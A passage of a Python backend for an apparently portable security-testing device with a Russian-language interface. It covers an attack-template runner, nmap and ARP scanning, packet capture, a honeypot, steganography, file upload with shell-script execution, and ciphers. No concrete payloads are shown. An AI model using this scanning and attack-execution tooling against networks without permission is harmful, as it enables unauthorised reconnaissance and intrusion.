        argv = ["bash", str(script_path)]
    else:
        argv = [
            _attack_template(str(part), values)
            for part in variant["argv"]
        ]

    missing = [
        tool for tool in variant.get("requires", [])
        if which(tool) is None
    ]
    command = shlex.join(argv)
    return {
        "spec": spec,
        "variant_name": variant_name,
        "variant": variant,
        "argv": argv,
        "command": command,
        "script": script_text,
        "missing": missing,
    }


def _attack_report(prepared: dict) -> str:
    spec = prepared["spec"]
    lines = [
        f"Атака: {spec['title']} / {prepared['variant_name']}",
        f"Категория: {spec['category']}",
        f"Команда: {prepared['command']}",
    ]
    note = prepared["variant"].get("note")
    if note:
        lines.append(f"Примечание: {note}")
    if prepared["missing"]:
        lines.append(
            "Не найдены инструменты: " + ", ".join(prepared["missing"])
            + ". Установите их на плате перед запуском."
        )
    else:
        lines.append("Инструменты: найдены")
    if prepared["script"]:
        lines += ["", "--- Сгенерированный скрипт ---", prepared["script"]]
    return "\n".join(lines)


def attack_preview(data: dict) -> dict:
    prepared = _attack_prepare(data)
    return {
        "output": _attack_report(prepared),
        "command": prepared["command"],
        "missing": prepared["missing"],
    }


def attack_run(data: dict) -> dict:
    prepared = _attack_prepare(data)
    report = _attack_report(prepared)
    if prepared["missing"]:
        return {
            "output": report + "\n\nЗапуск отменён: не хватает инструментов.",
            "command": prepared["command"],
            "missing": prepared["missing"],
        }
    timeout = as_int(data.get("timeout"), 30, 5, 180)
    try:
        output = run(prepared["argv"], timeout=timeout, check=False)
    except ApiError as exc:
        output = str(exc)
    if not output:
        output = "(пустой вывод; возможно, процесс ещё работает или завершился сразу)"
    return {
        "output": report + "\n\n--- Вывод ---\n" + output,
        "command": prepared["command"],
        "missing": [],
    }


# --------------------------------------------------------------------------- #
# Steganography API
# --------------------------------------------------------------------------- #

def _stego_bits_preview(data, limit: int = 4096) -> str:
    if isinstance(data, str):
        binary = data
    else:
        binary = "".join(f"{byte:08b}" for byte in data)
    if len(binary) > limit:
        binary = binary[:limit] + " … (показаны первые 4096 бит)"
    return binary


def _stego_data_url(mime: str, payload: bytes) -> str:
    return f"data:{mime};base64," + base64.b64encode(payload).decode("ascii")


def _load_stego_input(data: dict, files: dict, primary: str = "cover") -> bytes | None:
    blob = files.get(primary)
    if blob is None:
        path = str(data.get(primary + "_path") or data.get("path") or "")
        if path:
            blob = read_user_file(path)
    return blob


def stego_embed(data: dict, files: dict, filenames: dict | None = None) -> dict:
    filenames = filenames or {}
    cover = _load_stego_input(data, files, "cover")
    if cover is None:
        raise ApiError("Выберите PNG-изображение (поле cover)")
    if not cover.startswith(stego.PNG_SIGNATURE):
        raise ApiError("Контейнер должен быть PNG-изображением")

    mode = str(data.get("mode") or "extended").strip().lower()
    if mode not in ("extended", "compat"):
        raise ApiError("mode должен быть extended или compat")

    if mode == "compat":
        message = data.get("message")
        if message is None:
            secret_path = str(data.get("secret_path") or "")
            message = (
                read_user_file(secret_path).decode("utf-8", "replace")
                if secret_path else ""
            )
        message = str(message)
        if not message:
            raise ApiError("Для compat-режима введите текст сообщения")
        try:
            result = stego.encode(cover, message)
        except stego.StegoError as exc:
            raise ApiError(str(exc)) from exc
        return {
            "output": (
                f"Готово (compat). Сообщение: {len(message)} симв. / "
                f"{result.used_bits} бит.\n"
                f"Ёмкость изображения: {result.capacity_bits} бит "
                f"(~{result.capacity_bits // 8} симв.).\n"
                "Формат совместим со stylesuxx.github.io/steganography."
            ),
            "image": _stego_data_url("image/png", result.png),
            "binary": _stego_bits_preview(result.binary),
            "filename": "tamagotchi-hidden.png",
            "mode": "compat",
        }

    payload_kind = str(data.get("payload_kind") or "text").strip().lower()
    secret_file = files.get("secret_file")
    secret_path = str(data.get("secret_path") or "")
    filename = str(data.get("filename") or "").strip()

    if payload_kind == "file":
        if secret_file is None and secret_path:
            secret_file = read_user_file(secret_path)
        if secret_file is None:
            raise ApiError("Выберите файл для сокрытия (поле secret_file)")
        payload = bytes(secret_file)
        if not filename:
            filename = (
                os.path.basename(filenames.get("secret_file", ""))
                or os.path.basename(secret_path)
                or "secret.bin"
            )
    else:
        payload = str(data.get("message") or "").encode("utf-8")
        filename = ""

    if not payload:
        raise ApiError("Скрываемые данные пусты")
    if len(payload) > MAX_BODY:
        raise ApiError("Скрываемый файл слишком большой (лимит 16 МБ)")

    password = str(data.get("password") or "")
    bpc = as_int(data.get("bpc"), 1, 1, stego.EXT_MAX_BPC)
    compress = as_bool(data.get("compress"), True)

    try:
        result = stego.encode_extended(
            cover, payload, password=password, bpc=bpc,
            filename=filename, compress=compress,
        )
    except stego.StegoError as exc:
        raise ApiError(str(exc)) from exc

    details = [
        f"Готово (TAMA v1). Формат: {'файл' if filename else 'текст'}",
        f"Полезная нагрузка: {len(payload)} байт → в контейнере {result.payload_bytes} байт",
        f"Биты на канал: {result.bpc}; использовано {result.used_bits} из "
        f"{result.capacity_bits + result.header_bytes * 8} бит",
        f"Сжатие: {'zlib' if result.compressed else 'нет'}; "
        f"Шифрование: {'PBKDF2 + HMAC-SHA256' if result.encrypted else 'нет'}",
        f"Заголовок: {result.header_bytes} байт; имя файла: {result.filename or '—'}",
    ]
    return {
        "output": "\n".join(details),
        "image": _stego_data_url("image/png", result.png),
        "binary": "",
        "filename": "tamagotchi-hidden.png",
        "mode": "extended",
        "meta": {
            "bpc": result.bpc,
            "payload_bytes": result.payload_bytes,
            "payload_source_bytes": len(payload),
            "used_bits": result.used_bits,
            "capacity_bits": result.capacity_bits,
            "header_bytes": result.header_bytes,
            "encrypted": result.encrypted,
            "compressed": result.compressed,
            "filename": result.filename,
        },
    }


def stego_decode(data: dict, files: dict) -> dict:
    image = _load_stego_input(data, files, "image")
    if image is None:
        raise ApiError("Выберите PNG-изображение со скрытым сообщением (поле image)")

    mode = str(data.get("mode") or "auto").strip().lower()
    password = str(data.get("password") or "")
    try:
        result = stego.decode_any(image, password=password, mode=mode)
    except stego.StegoError as exc:
        raise ApiError(str(exc)) from exc

    flags = []
    if result.encrypted:
        flags.append("зашифровано")
    if result.compressed:
        flags.append("zlib")
    if result.filename:
        flags.append("файл")
    suffix = f" ({', '.join(flags)})" if flags else ""

    payload = {
        "output": (
            f"Извлечено байт: {len(result.data)}. Формат: {result.mode}{suffix}.\n"
            + (
                f"Имя файла: {result.filename}. "
                if result.filename else ""
            )
            + f"Бит на канал: {result.bpc}. "
            + ("Хвостовые нули отброшены (compat)." if result.mode == "compat" else "Длина точная (заголовок TAMA).")
        ),
        "text": result.text,
        "binary": _stego_bits_preview(result.data),
        "hex_preview": result.data[:128].hex(" "),
        "raw_preview": repr(result.raw_bytes[:64]),
        "mode": result.mode,
        "filename": result.filename,
        "size": len(result.data),
        "encrypted": result.encrypted,
        "compressed": result.compressed,
        "bpc": result.bpc,
    }
    if result.filename:
        mime = mimetypes.guess_type(result.filename)[0] or "application/octet-stream"
        payload["file"] = {
            "name": result.filename,
            "mime": mime,
            "base64": base64.b64encode(result.data).decode("ascii"),
        }
    return payload


def stego_analyze(data: dict, files: dict) -> dict:
    image = _load_stego_input(data, files, "image") or _load_stego_input(data, files, "cover")
    if image is None:
        raise ApiError("Выберите PNG-изображение (поле image или cover)")
    if not image.startswith(stego.PNG_SIGNATURE):
        raise ApiError("Файл не является PNG")
    try:
        info = stego.analyze(image)
    except stego.StegoError as exc:
        raise ApiError(str(exc)) from exc

    capacities = info["capacity_extended_bytes"]
    lines = [
        f"Размер: {info['width']}×{info['height']} px, каналов R/G/B: {info['channels']}.",
        f"Compat (stylesuxx, 1 бит на канал): ~{info['capacity_compat_bytes']} байт.",
        "TAMA v1 (заголовок {} байт):".format(info["header_bytes"]),
    ]
    for bpc in sorted(capacities, key=int):
        lines.append(f"  • {bpc} бит/канал: ~{capacities[bpc]} байт")
    lines.append(f"Альфа-канал: {'есть полупрозрачность' if info['has_alpha'] else 'непрозрачный'}.")
    return {"output": "\n".join(lines), "analysis": info}



# --------------------------------------------------------------------------- #
# Network Recon
# --------------------------------------------------------------------------- #

def local_subnet() -> str:
    raw = run(["ip", "-4", "-o", "addr", "show", "scope", "global"], check=False)
    match = re.search(r"inet (\d+\.\d+\.\d+\.\d+)/(\d+)", raw)
    if not match:
        raise ApiError("Не удалось определить локальную подсеть через ip addr")
    network = ipaddress.ip_network(f"{match.group(1)}/{match.group(2)}", strict=False)
    return str(network)


def network_arp_scan(data: dict) -> str:
    raw = ""
    source = ""
    if which("arp-scan"):
        raw = run(["arp-scan", "--localnet", "-q"], timeout=60, check=False)
        source = "arp-scan --localnet"
    elif which("ip"):
        raw = run(["ip", "neigh", "show"], check=False)
        source = "ip neigh (arp-scan не установлен)"

    if not raw:
        return "Устройства не найдены. Проверьте, что интерфейс поднят и есть соседи."

    lines = [f"Источник: {source}", ""]
    if source.startswith("arp-scan"):
        hosts = []
        for line in raw.splitlines():
            parts = line.split()
            if len(parts) >= 2 and re.match(r"^\d+\.\d+\.\d+\.\d+$", parts[0]):
                hosts.append((parts[0], parts[1]))
        if hosts:
            lines.append(f"{'IP':<18} MAC / Vendor")
            lines.append("-" * 70)
            for ip, mac in hosts:
                lines.append(f"{ip:<18} {mac}")
        else:
            lines.append(raw)
    else:
        lines.append(f"{'IP':<18} {'MAC':<20} STATE  DEVICE")
        lines.append("-" * 70)
        for line in raw.splitlines():
            parts = line.split()
            if len(parts) >= 5:
                lines.append(
                    f"{parts[0]:<18} {parts[4]:<20} {parts[1]:<6} {parts[2]}"
                )
            else:
                lines.append(line)
    lines.append("")
    lines.append(f"Найдено записей: {len(raw.splitlines())}")
    return "\n".join(lines)


def network_nmap(data: dict) -> str:
    if not which("nmap"):
        raise ApiError("Нужен nmap: apt-get install -y nmap")
    target = str(data.get("target") or "").strip()
    if not target:
        target = local_subnet()
    if target.startswith("-"):
        raise ApiError("Цель не может начинаться с '-'")
    mode = str(data.get("mode") or "discovery").strip()
    if mode == "ports":
        args = ["nmap", "-sT", "-T4", "--top-ports", "100", target]
        title = "Сканирование 100 популярных TCP-портов"
    else:
        args = ["nmap", "-sn", "-T4", target]
        title = "Обнаружение хостов в подсети"
    output = run(args, timeout=180, check=False)
    return f"Цель: {target}\nРежим: {title}\n\n" + (output or "(пустой вывод)")


def _protocol_from_tcpdump(line: str) -> str:
    parts = line.split()
    l4 = {"TCP", "UDP", "ICMP", "ICMP6", "IGMP", "GRE", "ESP", "AH", "SCTP"}
    other = {"ARP", "RARP", "STP", "LLC", "CDP", "LLDP", "IPv6", "802.11"}
    for index, token in enumerate(parts):
        if token in ("IP", "IP6"):
            for candidate in parts[index + 1:]:
                if candidate in l4:
                    return candidate
            return token
        if token in other:
            return token
    return "other"


def network_capture(data: dict) -> dict:
    duration = as_int(data.get("duration"), 10, 3, 120)
    packets = as_int(data.get("packets"), 200, 10, 2000)
    interface = str(data.get("interface") or "any").strip() or "any"
    preferred = str(data.get("tool") or "tcpdump").strip().lower()

    tool = ""
    if preferred == "tshark" and which("tshark"):
        tool = "tshark"
    elif which("tcpdump"):
        tool = "tcpdump"
    elif which("tshark"):
        tool = "tshark"
    else:
        raise ApiError("Нужен tcpdump или tshark: apt-get install -y tcpdump tshark")

    CAPTURE_DIR.mkdir(parents=True, exist_ok=True)
    outfile = CAPTURE_DIR / f"net-{time.strftime('%Y%m%d-%H%M%S')}.pcap"
    if tool == "tcpdump":
        command = [
            "timeout", str(duration), "tcpdump", "-ni", interface,
            "-c", str(packets), "-w", str(outfile),
        ]
    else:
        command = [
            "timeout", str(duration), "tshark", "-i", interface,
            "-c", str(packets), "-w", str(outfile),
        ]
    capture = run(command, timeout=duration + 20, check=False)

    rows: list[str] = []
    if tool == "tcpdump":
        rows = run(["tcpdump", "-nr", str(outfile)], timeout=30, check=False).splitlines()
    elif outfile.exists():
        rows = run(
            ["tshark", "-r", str(outfile), "-T", "fields",
             "-e", "frame.protocols", "-e", "ip.src", "-e", "ip.dst"],
            timeout=30, check=False,
        ).splitlines()
    rows = [
        row for row in rows
        if re.match(r"^\d\d:\d\d:\d\d", row) or (tool == "tshark" and row.strip())
    ]

    protocols: dict[str, int] = {}
    talkers: dict[str, int] = {}
    for row in rows:
        if tool == "tshark":
            fields = row.split("\t")
            proto = fields[0].strip().split(":")[-1] if fields else "?"
            addresses = [f.strip() for f in fields[1:] if f.strip()]
        else:
            proto = _protocol_from_tcpdump(row)
            match = re.search(
                r"(\d+\.\d+\.\d+\.\d+)\.\d+ > (\d+\.\d+\.\d+\.\d+)\.\d+", row
            )
            addresses = list(match.groups()) if match else []
        protocols[proto] = protocols.get(proto, 0) + 1
        for ip in addresses:
            talkers[ip] = talkers.get(ip, 0) + 1

    top_protocols = sorted(protocols.items(), key=lambda item: -item[1])[:10]
    top_talkers = sorted(talkers.items(), key=lambda item: -item[1])[:10]
    lines = [
        f"Инструмент : {tool}",
        f"Интерфейс  : {interface}",
        f"Длительность: {duration} с, лимит пакетов: {packets}",
        f"Файл       : {outfile.name}",
        "",
        "-- Сводка --",
        f"Захвачено пакетов: {len(rows)}",
        "Протоколы: " + (", ".join(f"{k}: {v}" for k, v in top_protocols) or "нет"),
        "Активные хосты: " + (
            ", ".join(f"{ip} ({count})" for ip, count in top_talkers) or "нет"
        ),
        "",
        "-- Первые строки --",
        "\n".join(rows[:40]) or "(пусто)",
        "",
        "-- Сообщения инструмента --",
        "\n".join(capture.splitlines()[-20:]) or "(пусто)",
    ]
    return {"output": "\n".join(lines), "files": [outfile.name]}


def _honeypot_banner(port: int) -> bytes:
    return {
        21: b"220 Tamagotchi FTP ready\r\n",
        23: b"login: ",
        80: b"HTTP/1.1 200 OK\r\nServer: Tamagotchi Honeypot\r\n\r\n",
        554: b"RTSP/1.0 200 OK\r\nServer: Tamagotchi Honeypot\r\n\r\n",
    }.get(port, b"")


def _honeypot_client(connection: socket.socket, port: int, address: tuple) -> None:
    try:
        connection.settimeout(8)
        banner = _honeypot_banner(port)
        if banner:
            connection.sendall(banner)
        try:
            payload = connection.recv(512)
        except OSError:
            payload = b""
        event = {
            "time": time.strftime("%Y-%m-%d %H:%M:%S"),
            "port": port,
            "peer": f"{address[0]}:{address[1]}",
            "data": repr(payload[:160]),
        }
        with HONEYPOT_LOCK:
            HONEYPOT_EVENTS.append(event)
            del HONEYPOT_EVENTS[:-200]
    finally:
        try:
            connection.close()
        except OSError:
            pass


def _honeypot_loop(listener: socket.socket, port: int, stop_event: threading.Event) -> None:
    listener.settimeout(0.5)
    while not stop_event.is_set():
        try:
            connection, address = listener.accept()
        except socket.timeout:
            continue
        except OSError:
            break
        threading.Thread(
            target=_honeypot_client, args=(connection, port, address), daemon=True
        ).start()


def honeypot_start(data: dict) -> str:
    raw_ports = data.get("ports")
    if isinstance(raw_ports, str):
        ports = [int(p.strip()) for p in raw_ports.split(",") if p.strip()]
    elif isinstance(raw_ports, list):
        ports = [int(p) for p in raw_ports]
    else:
        ports = list(HONEYPOT_PORTS)
    ports = [p for p in ports if p in HONEYPOT_PORTS]
    if not ports:
        raise ApiError(f"Разрешены только порты: {', '.join(map(str, HONEYPOT_PORTS))}")

    lines = []
    started: list[int] = []
    for port in ports:
        if port in HONEYPOT_SERVERS:
            lines.append(f"{port}: уже слушает")
            continue
        listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try:
            listener.bind(("0.0.0.0", port))
            listener.listen(16)
        except OSError as exc:
            listener.close()
            lines.append(f"{port}: не удалось слушать — {exc}")
            continue
        stop_event = threading.Event()
        thread = threading.Thread(
            target=_honeypot_loop, args=(listener, port, stop_event), daemon=True
        )
        thread.start()
        HONEYPOT_SERVERS[port] = (listener, thread, stop_event)
        started.append(port)
        lines.append(f"{port}: ловушка запущена")

    if started:
        with HONEYPOT_LOCK:
            HONEYPOT_EVENTS.append({
                "time": time.strftime("%Y-%m-%d %H:%M:%S"),
                "port": 0,
                "peer": "system",
                "data": f"Запущены ловушки: {', '.join(map(str, started))}",
            })
    return "\n".join(lines)


def honeypot_stop(data: dict) -> str:
    raw_ports = data.get("ports")
    if raw_ports:
        if isinstance(raw_ports, str):
            ports = [int(p.strip()) for p in raw_ports.split(",") if p.strip()]
        else:
            ports = [int(p) for p in raw_ports]
    else:
        ports = list(HONEYPOT_SERVERS)
    lines = []
    for port in ports:
        entry = HONEYPOT_SERVERS.pop(port, None)
        if not entry:
            lines.append(f"{port}: не запущена")
            continue
        listener, thread, stop_event = entry
        stop_event.set()
        try:
            listener.close()
        except OSError:
            pass
        thread.join(timeout=2)
        lines.append(f"{port}: остановлена")
    return "\n".join(lines) or "Ловушки не запущены"


def honeypot_status(data: dict | None = None) -> dict:
    running = sorted(HONEYPOT_SERVERS)
    with HONEYPOT_LOCK:
        events = list(HONEYPOT_EVENTS)
    lines = [
        "Ловушки (honeypot): " + (
            ", ".join(map(str, running)) if running else "не запущены"
        ),
        f"Порты по умолчанию: {', '.join(map(str, HONEYPOT_PORTS))}",
        "",
        f"-- Подключения ({len(events)}) --",
    ]
    if events:
        for event in events[-50:]:
            lines.append(
                f"{event['time']}  port {event['port']:<4}  {event['peer']:<24}  {event['data']}"
            )
    else:
        lines.append("Пока никто не стучался.")
    return {"output": "\n".join(lines), "running": running, "events": events}


# --------------------------------------------------------------------------- #
# Files
# --------------------------------------------------------------------------- #

def resolve_user_path(raw: str, default: str = "~") -> Path:
    text = str(raw or "").strip() or default
    if text.startswith("/~"):
        text = str(HOME_DIR) + text[2:]
    elif text == "~":
        text = str(HOME_DIR)
    elif text.startswith("~/"):
        text = str(HOME_DIR) + text[1:]
    resolved = Path(text).expanduser().resolve()
    if not any(resolved.is_relative_to(Path(root).resolve()) for root in ALLOWED_PATH_ROOTS):
        raise ApiError("Путь вне разрешённых каталогов (/root, /opt/tamagotchi, /tmp, /mnt, /media, /home)")
    return resolved


def _file_size(path: Path) -> str:
    try:
        size = path.stat().st_size
    except OSError:
        return "?"
    for unit in ("B", "KB", "MB", "GB"):
        if size < 1024 or unit == "GB":
            return f"{size:.0f} {unit}" if unit == "B" else f"{size:.1f} {unit}"
        size /= 1024
    return str(size)


def files_list(data: dict) -> dict:
    target = resolve_user_path(data.get("path") or "~")
    if not target.exists():
        raise ApiError(f"Каталог не найден: {target}")
    if not target.is_dir():
        target = target.parent
    entries = []
    try:
        children = sorted(target.iterdir(), key=lambda p: (p.is_file(), p.name.lower()))
    except OSError as exc:
        raise ApiError(f"Не удалось прочитать каталог: {exc}") from exc
    lines = [
        f"Каталог: {target}",
        f"Родитель: {target.parent}",
        "",
        f"{'ТИП':<6} {'РАЗМЕР':>10} {'ИЗМЕНЁН':<20} ИМЯ",
        "-" * 78,
    ]
    for child in children:
        try:
            stat = child.stat()
        except OSError:
            continue
        kind = "DIR" if child.is_dir() else ("LINK" if child.is_symlink() else "FILE")
        modified = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime(stat.st_mtime))
        lines.append(
            f"{kind:<6} {_file_size(child):>10} {modified:<20} {child.name}"
        )
        entries.append({
            "name": child.name,
            "path": str(child),
            "type": "dir" if child.is_dir() else "file",
            "size": stat.st_size,
        })
    if len(children) == 0:
        lines.append("(пусто)")
    return {"output": "\n".join(lines), "path": str(target), "entries": entries}


def files_upload(data: dict, files: dict, filenames: dict) -> str:
    field = "file" if "file" in files else ("upload" if "upload" in files else "")
    payload = files.get(field)
    if payload is None:
        raise ApiError("Выберите файл для загрузки (поле file)")
    name = Path(filenames.get(field, "upload.bin")).name
    name = name.replace("\\", "/").split("/")[-1]
    if not name or name in (".", "..") or "\x00" in name:
        raise ApiError("Некорректное имя файла")
    target_dir = resolve_user_path(data.get("path") or "~")
    if not target_dir.is_dir():
        raise ApiError(f"Каталог не найден: {target_dir}")
    target = target_dir / name
    if target.exists() and str(data.get("overwrite", "false")).lower() not in ("1", "true", "yes"):
        raise ApiError(f"Файл уже существует: {target}")
    try:
        target.write_bytes(payload)
    except OSError as exc:
        raise ApiError(f"Не удалось записать файл: {exc}") from exc
    return f"Загружено: {target}\nРазмер: {len(payload)} байт"


def files_run_sh(data: dict) -> str:
    target = resolve_user_path(data.get("path") or "")
    if not target.is_file():
        raise ApiError(f"Файл не найден: {target}")
    if target.suffix.lower() != ".sh":
        raise ApiError("Запускать разрешено только .sh файлы")
    if str(data.get("confirm", "")).lower() not in ("1", "true", "yes"):
        raise ApiError("Нужно подтверждение запуска (confirm=true)")
    timeout = as_int(data.get("timeout"), 120, 1, 600)
    try:
        proc = subprocess.run(
            ["bash", str(target)],
            cwd=str(target.parent),
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            timeout=timeout,
        )
    except subprocess.TimeoutExpired:
        raise ApiError(f"Таймаут запуска {target} ({timeout} с)") from None
    output = proc.stdout.decode("utf-8", "replace").strip()
    return (
        f"$ bash {target}\nКод возврата: {proc.returncode}\n\n"
        + (output[:65536] or "(пустой вывод)")
    )


def files_delete(data: dict) -> str:
    target = resolve_user_path(data.get("path") or "")
    if str(data.get("confirm", "")).lower() not in ("1", "true", "yes"):
        raise ApiError("Нужно подтверждение удаления (confirm=true)")
    if not target.is_file():
        raise ApiError(f"Файл не найден: {target}")
    try:
        target.unlink()
    except OSError as exc:
        raise ApiError(f"Не удалось удалить: {exc}") from exc
    return f"Удалено: {target}"


# --------------------------------------------------------------------------- #
# Encodings and ciphers
# --------------------------------------------------------------------------- #

B58_ALPHABET = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"


def _b58encode(raw: bytes) -> str:
    leading = len(raw) - len(raw.lstrip(b"\x00"))
    number = int.from_bytes(raw, "big")
    encoded = ""
    while number:
        number, remainder = divmod(number, 58)
        encoded = B58_ALPHABET[remainder] + encoded
    return B58_ALPHABET[0] * leading + (encoded or "")


def _b58decode(text: str) -> bytes:
    number = 0
    for char in text:
        if char not in B58_ALPHABET:
            raise ApiError("Некорректный Base58 символ")
        number = number * 58 + B58_ALPHABET.index(char)
    leading = len(text) - len(text.lstrip(B58_ALPHABET[0]))
    body = number.to_bytes((number.bit_length() + 7) // 8, "big") if number else b""
    return b"\x00" * leading + body


GOST_SBOXES = {
    "magma": [
        [12, 4, 6, 2, 10, 5, 11, 9, 14, 8, 13, 7, 0, 3, 15, 1],
        [6, 8, 2, 3, 9, 10, 5, 12, 1, 14, 4, 7, 11, 13, 0, 15],
        [11, 3, 5, 8, 2, 15, 10, 13, 14, 1, 7, 4, 12, 9, 6, 0],
        [12, 8, 2, 1, 13, 4, 15, 6, 7, 0, 10, 5, 3, 14, 9, 11],
        [7, 15, 5, 10, 8, 1, 6, 13, 0, 9, 3, 14, 11, 4, 2, 12],
        [5, 13, 15, 6, 9, 2, 12, 10, 11, 7, 8, 1, 4, 3, 14, 0],
        [8, 14, 2, 5, 6, 9, 1, 12, 15, 4, 11, 0, 13, 10, 3, 7],
        [1, 7, 14, 13, 0, 5, 8, 3, 4, 15, 10, 6, 9, 12, 11, 2],
    ],
    "cryptopro": [
        [10, 4, 5, 6, 8, 1, 3, 7, 13, 12, 14, 0, 9, 2, 11, 15],
        [5, 15, 4, 0, 2, 13, 11, 9, 1, 7, 6, 3, 12, 14, 10, 8],
        [7, 15, 12, 14, 9, 4, 1, 0, 3, 11, 5, 2, 6, 10, 8, 13],
        [4, 10, 7, 12, 0, 15, 2, 8, 14, 1, 6, 5, 13, 11, 9, 3],
        [7, 6, 4, 11, 9, 12, 2, 10, 1, 8, 0, 14, 15, 13, 3, 5],
        [7, 6, 2, 4, 13, 9, 15, 0, 10, 1, 5, 11, 8, 14, 12, 3],
        [13, 14, 4, 1, 7, 0, 5, 10, 3, 12, 8, 15, 6, 2, 9, 11],
        [1, 3, 10, 9, 5, 11, 4, 15, 8, 6, 7, 14, 13, 0, 2, 12],
    ],
}


def _gost_rol11(value: int) -> int:
    return ((value << 11) | (value >> 21)) & 0xFFFFFFFF


def _gost_f(value: int, subkey: int, sboxes: list[list[int]]) -> int:
    value = (value + subkey) & 0xFFFFFFFF
    substituted = 0
    for index in range(8):
        substituted |= sboxes[index][(value >> (4 * index)) & 0xF] << (4 * index)
    return _gost_rol11(substituted)


def _gost_round_keys(key: bytes, order: str) -> list[int]:
    words = [int.from_bytes(key[i:i + 4], order) for i in range(0, 32, 4)]
    return words * 3 + words[::-1]


def _gost_block(keys: list[int], block: bytes, sboxes: list[list[int]], magma: bool) -> bytes:
    order = "big" if magma else "little"
    first, second = (int.from_bytes(block[i:i + 4], order) for i in (0, 4))
    a0, a1 = (second, first) if magma else (first, second)
    for index in range(31):
        a0, a1 = _gost_f(a0, keys[index], sboxes) ^ a1, a0
    a1 = _gost_f(a0, keys[31], sboxes) ^ a1
    pair = (a1, a0) if magma else (a0, a1)
    return b"".join(word.to_bytes(4, order) for word in pair)


def _gost_crypt(data: dict, decrypt: bool) -> str:
    variant = str(data.get("variant") or "magma").strip().lower()
    if variant not in GOST_SBOXES:
        raise ApiError("variant: magma или cryptopro")
    key_hex = re.sub(r"[^0-9a-fA-F]", "", str(data.get("key") or ""))
    if len(key_hex) != 64:
        raise ApiError("Ключ GOST: 64 hex-символа (256 бит)")
    key = bytes.fromhex(key_hex)
    iv_hex = re.sub(r"[^0-9a-fA-F]", "", str(data.get("iv") or "0000000000000000"))
    if len(iv_hex) != 16:
        raise ApiError("IV GOST: 16 hex-символов (64 бита)")
    iv = bytes.fromhex(iv_hex)

    magma = variant == "magma"
    order = "big" if magma else "little"
    keys = _gost_round_keys(key, order)
    if decrypt:
        keys = keys[::-1]

    text = "".join(str(data.get("text") or "").split())
    if decrypt:
        try:
            payload = base64.b64decode(text, validate=True)
        except Exception as exc:
            raise ApiError(f"Некорректный base64: {exc}") from exc
        if not payload or len(payload) % 8:
            raise ApiError("Длина шифротекста GOST должна быть кратной 8 байтам")
        blocks = [payload[i:i + 8] for i in range(0, len(payload), 8)]
        previous = iv
        plain = bytearray()
        for block in blocks:
            plain.extend(bytes(a ^ b for a, b in zip(_gost_block(keys, block, GOST_SBOXES[variant], magma), previous)))
            previous = block
        padding = plain[-1]
        if not 1 <= padding <= 8 or plain[-padding:] != bytes([padding]) * padding:
            raise ApiError("Неверный ключ/IV или повреждённый шифротекст")
        result = bytes(plain[:-padding]).decode("utf-8", "replace")
    else:
        raw = str(data.get("text") or "").encode("utf-8")
        padding = 8 - (len(raw) % 8)
        raw += bytes([padding]) * padding
        previous = iv
        encrypted = bytearray()
        for i in range(0, len(raw), 8):
            block = bytes(a ^ b for a, b in zip(raw[i:i + 8], previous))
            previous = _gost_block(keys, block, GOST_SBOXES[variant], magma)
            encrypted.extend(previous)
        result = base64.b64encode(bytes(encrypted)).decode("ascii")
    return result


def _openssl_crypt(data: dict, cipher: str, decrypt: bool) -> str:
    if not which("openssl"):
        raise ApiError("Нужен openssl")
    password = str(data.get("key") or data.get("password") or "")
    if not password:
        raise ApiError("Укажите пароль/ключ")
    text = "".join(str(data.get("text") or "").split())
    if not text:
        raise ApiError("Введите текст")
    args = ["openssl", "enc"]
    if cipher == "blowfish":
        args += ["-provider", "legacy", "-provider", "default"]
    args += [f"-{cipher}", "-a", "-A", "-pbkdf2", "-salt", "-pass", f"pass:{password}"]
    if decrypt:
        args.append("-d")
    proc = subprocess.run(
        args,
        input=text.encode("utf-8"),
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        timeout=30,
    )
    if proc.returncode != 0:
        raise ApiError(proc.stderr.decode("utf-8", "replace").strip() or "Ошибка openssl")
    return proc.stdout.decode("utf-8", "replace").strip()


def encoding_convert(data: dict) -> dict:
    algorithm = str(data.get("algorithm") or "base64").strip().lower()
    mode = str(data.get("mode") or "encrypt").strip().lower()
    decrypt = mode in ("decrypt", "decode")
    text = str(data.get("text") or "")

    if algorithm in ("base64", "base32", "base16", "base85", "base58"):
        if decrypt:
            if algorithm == "base64":
                raw = base64.b64decode("".join(text.split()), validate=True)
            elif algorithm == "base32":
                raw = base64.b32decode("".join(text.split()).upper(), casefold=True)
            elif algorithm == "base16":
                raw = base64.b16decode("".join(text.split()).upper(), casefold=True)
            elif algorithm == "base85":
                raw = base64.b85decode("".join(text.split()).encode("ascii"))
            else:
                raw = _b58decode(text.strip())
            result = raw.decode("utf-8", "replace")
        else:
            raw = text.encode("utf-8")
            if algorithm == "base64":
                result = base64.b64encode(raw).decode("ascii")
            elif algorithm == "base32":
                result = base64.b32encode(raw).decode("ascii")
            elif algorithm == "base16":
                result = base64.b16encode(raw).decode("ascii")
            elif algorithm == "base85":
                result = base64.b85encode(raw).decode("ascii")
            else:
                result = _b58encode(raw)
        return {"output": result, "result": result}

    if algorithm == "rot13":
        result = text.translate(
            str.maketrans(
                "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz",
                "NOPQRSTUVWXYZABCDEFGHIJKLMnopqrstuvwxyzabcdefghijklm",
            )
        )
        return {"output": result, "result": result}

    if algorithm == "atbash":
        result = text.translate(
            str.maketrans(
                "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789",
                "ZYXWVUTSRQPONMLKJIHGFEDCBAzyxwvutsrqponmlkjihgfedcba9876543210",
            )
        )
        return {"output": result, "result": result}

    if algorithm == "vigenere":
        keyword = re.sub(r"[^A-Za-z]", "", str(data.get("key") or ""))
        if not keyword:
            raise ApiError("Укажите ключ для Vigenere")
        shift = [ord(char.lower()) - ord("a") for char in keyword]
        result = []
        index = 0
        for char in text:
            if char.isalpha() and char.isascii():
                base = ord("A") if char.isupper() else ord("a")
                offset = shift[index % len(shift)]
                if decrypt:
                    offset = -offset
                result.append(chr((ord(char) - base + offset) % 26 + base))
                index += 1
            else:
                result.append(char)
        value = "".join(result)
        return {"output": value, "result": value}

    if algorithm in ("aes", "des", "3des", "blowfish"):
        cipher = {
